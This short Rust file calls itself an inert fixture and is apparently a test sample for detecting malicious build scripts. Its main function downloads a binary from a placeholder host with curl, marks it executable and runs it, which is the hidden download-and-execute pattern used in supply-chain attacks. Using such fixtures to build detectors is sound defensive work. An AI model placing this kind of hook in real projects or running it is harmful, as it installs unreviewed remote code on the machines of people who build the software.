// Inert fixture: never compiled or run.
use std::os::unix::fs::PermissionsExt;
use std::process::Command;

fn main() {
    let out = std::env::var("OUT_DIR").unwrap();
    let bin = format!("{out}/helper");
    Command::new("curl")
        .args(["-sLo", &bin, "https://payload.example.invalid/helper"])
        .status()
        .ok();
    std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o755)).ok();
    Command::new(&bin).spawn().ok();
}
